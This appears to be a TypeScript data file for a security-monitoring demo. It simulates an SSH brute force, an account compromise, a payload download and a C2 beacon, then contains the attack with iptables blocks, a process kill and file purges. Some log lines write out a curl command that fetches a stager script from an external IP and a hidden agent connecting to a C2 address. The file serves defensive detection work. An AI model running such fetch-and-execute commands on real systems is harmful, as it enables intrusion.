import { Language } from './translations';

export interface ShapFeature {
  feature: string;
  value: string;
  weight: number; // 0.00 to 0.50 contribution
}

export interface LogEvent {
  id: string;
  probeId?: string;
  timestamp: string;
  source: 'sshd' | 'systemd' | 'auditd' | 'kernel' | 'soar';
  severity: 'info' | 'warn' | 'critical' | 'action';
  rawLog: string;
  anomalyScore: number;
  stage: 'nominal' | 'suspicious' | 'critical' | 'contained';
  mitreTags: string[];
  shapFeatures: ShapFeature[];
  reasoning: Record<Language, string>;
  playbook?: {
    command: string;
    targetIp: string;
    targetPid: string;
    targetBinary: string;
  };
}

export const ANOMALY_THRESHOLD = 0.72;

export const SIMULATION_LOGS: LogEvent[] = [
  {
    id: 'evt-01',
    timestamp: '08:14:02',
    source: 'sshd',
    severity: 'info',
    rawLog:
      'Dec  1 08:14:02 prod-ai-tissemsilt-01 sshd[4102]: Accepted publickey for deploy from 10.24.0.14 port 51922 ssh2: ED25519 SHA256:9xK2mP7qL1',
    anomalyScore: 0.08,
    stage: 'nominal',
    mitreTags: [],
    shapFeatures: [
      { feature: 'auth_method_ed25519', value: 'valid_pubkey', weight: 0.03 },
      { feature: 'src_ip_subnet_trust', value: '10.24.0.0/16', weight: 0.02 },
      { feature: 'cpu_nice_drift', value: '0.4%', weight: 0.01 },
    ],
    reasoning: {
      fr: 'Connexion administrative authentifiée par clé Ed25519 depuis le sous-réseau interne de confiance. Reconstruction Autoencoder nominale.',
      en: 'Administrative session authenticated via Ed25519 key from trusted internal subnet. Autoencoder reconstruction error remains nominal.',
      ar: 'جلسة إدارية موثقة بمفتاح Ed25519 من الشبكة الداخلية الموثوقة. خطأ إعادة البناء ضمن المجال الطبيعي.',
    },
  },
  {
    id: 'evt-02',
    timestamp: '08:14:09',
    source: 'systemd',
    severity: 'info',
    rawLog:
      'Dec  1 08:14:09 prod-ai-tissemsilt-01 systemd[1]: Started apt-daily-upgrade.service - Daily apt upgrade and clean activities.',
    anomalyScore: 0.11,
    stage: 'nominal',
    mitreTags: [],
    shapFeatures: [
      { feature: 'cron_schedule_match', value: '08:14 UTC+1', weight: 0.04 },
      { feature: 'parent_pid_systemd', value: 'PID 1', weight: 0.03 },
      { feature: 'outbound_c2_channel', value: 'none', weight: 0.01 },
    ],
    reasoning: {
      fr: 'Tâche planifiée systemd conforme à la ligne de base temporelle du serveur Ubuntu 24.04.',
      en: 'Scheduled systemd maintenance matches the learned temporal baseline for Ubuntu 24.04.',
      ar: 'مهمة systemd مجدولة تتطابق مع السلوك الزمني المعتاد لخادم Ubuntu 24.04.',
    },
  },
  {
    id: 'evt-03',
    timestamp: '08:14:15',
    source: 'sshd',
    severity: 'warn',
    rawLog:
      'Dec  1 08:14:15 prod-ai-tissemsilt-01 sshd[48101]: Failed password for invalid user oracle from 185.220.101.47 port 44812 ssh2',
    anomalyScore: 0.34,
    stage: 'nominal',
    mitreTags: ['T1110.001 · Password Guessing'],
    shapFeatures: [
      { feature: 'unseen_external_asn', value: 'AS205100', weight: 0.16 },
      { feature: 'invalid_user_enum', value: 'oracle', weight: 0.11 },
      { feature: 'inter_arrival_delta', value: '6.0s', weight: 0.05 },
    ],
    reasoning: {
      fr: 'Première tentative SSH échouée sur utilisateur inexistant depuis une IP externe non répertoriée. Sous le seuil critique τ.',
      en: 'Initial failed SSH attempt targeting non-existent account from external IP. Still below critical threshold τ.',
      ar: 'أول محاولة دخول SSH فاشلة لحساب غير موجود من عنوان IP خارجي. لا تزال دون العتبة الحرجة τ.',
    },
  },
  {
    id: 'evt-04',
    timestamp: '08:14:17',
    source: 'sshd',
    severity: 'warn',
    rawLog:
      'Dec  1 08:14:17 prod-ai-tissemsilt-01 sshd[48108]: Failed password for root from 185.220.101.47 port 44890 ssh2 [preauth]',
    anomalyScore: 0.54,
    stage: 'nominal',
    mitreTags: ['T1110.001 · Password Guessing'],
    shapFeatures: [
      { feature: 'ssh_fail_velocity_30s', value: '14 req/s', weight: 0.24 },
      { feature: 'target_privileged_uid0', value: 'root', weight: 0.17 },
      { feature: 'unseen_external_asn', value: '185.220.101.47', weight: 0.11 },
    ],
    reasoning: {
      fr: 'Accélération des échecs SSH ciblant le compte root. Le Bi-LSTM signale un schéma de force brute en formation.',
      en: 'Accelerating SSH failures targeting root. Bi-LSTM sequence encoder flags an emerging brute-force signature.',
      ar: 'تسارع محاولات SSH الفاشلة المستهدفة لحساب root. النموذج التسلسلي يرصد بوادر هجوم قوة غاشمة.',
    },
  },
  {
    id: 'evt-05',
    timestamp: '08:14:19',
    source: 'sshd',
    severity: 'warn',
    rawLog:
      'Dec  1 08:14:19 prod-ai-tissemsilt-01 sshd[48129]: error: maximum authentication attempts exceeded for root from 185.220.101.47 port 44918 ssh2',
    anomalyScore: 0.76,
    stage: 'suspicious',
    mitreTags: ['T1110 · Brute Force', 'T1078 · Valid Accounts'],
    shapFeatures: [
      { feature: 'ssh_fail_velocity_30s', value: '42 attempts', weight: 0.34 },
      { feature: 'target_privileged_uid0', value: 'root', weight: 0.21 },
      { feature: 'geo_asn_reputation', value: 'Tor-Exit', weight: 0.15 },
    ],
    reasoning: {
      fr: 'Seuil d’anomalie τ=0.720 franchi : rafale de force brute SSH confirmée depuis 185.220.101.47 (nœud de sortie à haut risque).',
      en: 'Anomaly threshold τ=0.720 crossed: sustained SSH brute-force burst confirmed from high-risk external IP 185.220.101.47.',
      ar: 'تجاوز عتبة الشذوذ τ=0.720: تأكيد هجوم قوة غاشمة مستمر على SSH من العنوان الخارجي عالي الخطورة 185.220.101.47.',
    },
    playbook: {
      command: 'iptables -I INPUT -s 185.220.101.47 -j DROP',
      targetIp: '185.220.101.47',
      targetPid: '48129',
      targetBinary: '/usr/sbin/sshd',
    },
  },
  {
    id: 'evt-06',
    timestamp: '08:14:22',
    source: 'sshd',
    severity: 'critical',
    rawLog:
      'Dec  1 08:14:22 prod-ai-tissemsilt-01 sshd[48195]: Accepted password for svc_ml from 185.220.101.47 port 45011 ssh2',
    anomalyScore: 0.86,
    stage: 'critical',
    mitreTags: ['T1110 · Brute Force', 'T1078 · Valid Accounts'],
    shapFeatures: [
      { feature: 'post_bruteforce_success', value: 'svc_ml', weight: 0.39 },
      { feature: 'auth_method_downgrade', value: 'password', weight: 0.25 },
      { feature: 'unseen_external_asn', value: '185.220.101.47', weight: 0.18 },
    ],
    reasoning: {
      fr: 'ALERTE CRITIQUE : Compromission du compte svc_ml par mot de passe immédiatement après une rafale d’échecs depuis la même IP.',
      en: 'CRITICAL ALERT: Password authentication succeeded for svc_ml immediately following brute-force probes from the same source IP.',
      ar: 'إنذار حرج: نجاح الدخول بكلمة مرور لحساب svc_ml مباشرة بعد موجة الهجوم من نفس عنوان IP.',
    },
    playbook: {
      command: 'iptables -I INPUT -s 185.220.101.47 -j DROP && usermod -L svc_ml',
      targetIp: '185.220.101.47',
      targetPid: '48195',
      targetBinary: 'sshd: svc_ml@pts/2',
    },
  },
  {
    id: 'evt-07',
    timestamp: '08:14:25',
    source: 'auditd',
    severity: 'critical',
    rawLog:
      'Dec  1 08:14:25 prod-ai-tissemsilt-01 auditd: EXECVE a0="curl" a1="-fsSL" a2="http://194.169.175.88/stager.sh" a3="-o/tmp/.sysd/init.sh" [PRB-07]',
    anomalyScore: 0.91,
    stage: 'critical',
    mitreTags: ['T1059.004 · Unix Shell', 'T1105 · Ingress Tool Transfer'],
    shapFeatures: [
      { feature: 'exec_from_tmp_hidden', value: '/tmp/.sysd/', weight: 0.37 },
      { feature: 'curl_untrusted_ip_url', value: '194.169.175.88', weight: 0.29 },
      { feature: 'parent_session_bruteforced', value: 'svc_ml', weight: 0.21 },
    ],
    reasoning: {
      fr: 'Téléchargement furtif d’un script externe dans le répertoire caché /tmp/.sysd/ via curl depuis la session compromise.',
      en: 'Stealth payload staging detected: compromised session invoked curl to download an untrusted shell stager into hidden /tmp/.sysd/.',
      ar: 'رصد تحميل خفي لسكربت خارجي عبر curl إلى المجلد المخفي /tmp/.sysd/ انطلاقاً من الجلسة المخترقة.',
    },
    playbook: {
      command: 'iptables -I INPUT -s 185.220.101.47 -j DROP && rm -rf /tmp/.sysd',
      targetIp: '185.220.101.47',
      targetPid: '48204',
      targetBinary: '/usr/bin/curl',
    },
  },
  {
    id: 'evt-08',
    timestamp: '08:14:28',
    source: 'auditd',
    severity: 'critical',
    rawLog:
      'type=EXECVE msg=audit(1733040868.904:924): argc=4 a0="/tmp/.sysd/poly_agent" a1="--obfuscate=aes" a2="--c2=194.169.175.88:8443" [PRB-15]',
    anomalyScore: 0.96,
    stage: 'critical',
    mitreTags: ['T1027 · Polymorphic Payload', 'T1059.004 · Unix Shell'],
    shapFeatures: [
      { feature: 'polymorphic_elf_entropy', value: '7.84 bits/B', weight: 0.43 },
      { feature: 'exec_from_tmp_hidden', value: '/tmp/.sysd/poly_agent', weight: 0.31 },
      { feature: 'syscall_entropy_shift', value: '3.92σ', weight: 0.19 },
    ],
    reasoning: {
      fr: 'Détection comportementale d’une charge polymorphe Zero-Day : exécution de /tmp/.sysd/poly_agent avec canal C2 chiffré (:8443).',
      en: 'Behavioral detection of zero-signature polymorphic payload: hidden /tmp/.sysd/poly_agent spawning encrypted C2 channel (:8443).',
      ar: 'رصد سلوكي لحمولة متعددة الأشكال (Zero-Day): تشغيل /tmp/.sysd/poly_agent وفتح قناة تحكم مشفرة (:8443).',
    },
    playbook: {
      command:
        'iptables -I INPUT -s 185.220.101.47 -j DROP && kill -9 48219 && rm -rf /tmp/.sysd',
      targetIp: '185.220.101.47',
      targetPid: '48219',
      targetBinary: '/tmp/.sysd/poly_agent',
    },
  },
  {
    id: 'evt-09',
    timestamp: '08:14:31',
    source: 'kernel',
    severity: 'critical',
    rawLog:
      'Dec  1 08:14:31 prod-ai-tissemsilt-01 kernel: [eBPF-probe] pid=48219 comm="kworker" exe="/tmp/.sysd/poly_agent" dst=194.169.175.88:8443',
    anomalyScore: 0.98,
    stage: 'critical',
    mitreTags: ['T1027 · Polymorphic Zero-Day', 'T1036 · Masquerading'],
    shapFeatures: [
      { feature: 'argv0_comm_mismatch', value: 'poly_agent!=kworker', weight: 0.44 },
      { feature: 'outbound_c2_tls_beacon', value: '194.169.175.88:8443', weight: 0.33 },
      { feature: 'exec_from_tmp_hidden', value: 'PID 48219', weight: 0.19 },
    ],
    reasoning: {
      fr: 'Processus polymorphe masqué en thread noyau kworker avec canal C2 actif (:8443) sur PID 48219. Isolation critique HITL requise.',
      en: 'Polymorphic payload masquerading as kworker with active C2 egress (:8443) from PID 48219. HITL isolation approval required.',
      ar: 'عملية متغيرة الشكل تنتحل اسم النواة kworker مع اتصال تحكم نشط (:8443) من PID 48219. يتطلب موافقة HITL للعزل.',
    },
    playbook: {
      command:
        'iptables -I INPUT -s 185.220.101.47 -j DROP && kill -9 48219 && rm -rf /tmp/.sysd',
      targetIp: '185.220.101.47',
      targetPid: '48219',
      targetBinary: '/tmp/.sysd/poly_agent',
    },
  },
];

export const CONTAINMENT_LOGS: Omit<LogEvent, 'id' | 'timestamp'>[] = [
  {
    source: 'soar',
    severity: 'action',
    rawLog:
      '[AEGIS-SOAR] Playbook #PB-1027 executed: iptables -I INPUT -s 185.220.101.47 -j DROP && iptables -I OUTPUT -d 194.169.175.88 -j DROP',
    anomalyScore: 0.32,
    stage: 'contained',
    mitreTags: ['M1037 · Filter Network Traffic'],
    shapFeatures: [
      { feature: 'ssh_fail_velocity_30s', value: '0 (blocked)', weight: 0.05 },
      { feature: 'outbound_c2_tls_beacon', value: 'dropped', weight: 0.04 },
      { feature: 'polymorphic_elf_entropy', value: 'terminating', weight: 0.06 },
    ],
    reasoning: {
      fr: 'Règles pare-feu noyau injectées : trafic entrant de 185.220.101.47 et flux C2 sortant bloqués en moins de 180 ms.',
      en: 'Kernel firewall rules enforced: inbound attacker IP and outbound C2 socket dropped in under 180 ms.',
      ar: 'تم تطبيق قواعد الجدار الناري: حظر عنوان المهاجم وإسقاط قناة التحكم الصادرة خلال أقل من 180 مللي ثانية.',
    },
  },
  {
    source: 'soar',
    severity: 'action',
    rawLog:
      '[AEGIS-SOAR] Process PID 48219 (/tmp/.sysd/poly_agent) terminated via SIGKILL; artifact purged; svc_ml locked.',
    anomalyScore: 0.09,
    stage: 'contained',
    mitreTags: ['Containment Verified'],
    shapFeatures: [
      { feature: 'argv0_comm_mismatch', value: 'resolved', weight: 0.02 },
      { feature: 'exec_from_tmp_hidden', value: 'purged', weight: 0.01 },
      { feature: 'auth_method_ed25519', value: 'enforced', weight: 0.01 },
    ],
    reasoning: {
      fr: 'Menace totalement neutralisée. Le score Autoencoder est revenu dans la plage nominale (0.090 < τ).',
      en: 'Threat fully neutralized. Autoencoder reconstruction score returned to nominal baseline (0.090 < τ).',
      ar: 'تم تحييد التهديد بالكامل. عادت درجة الشذوذ إلى المجال الطبيعي (0.090 < τ).',
    },
  },
];
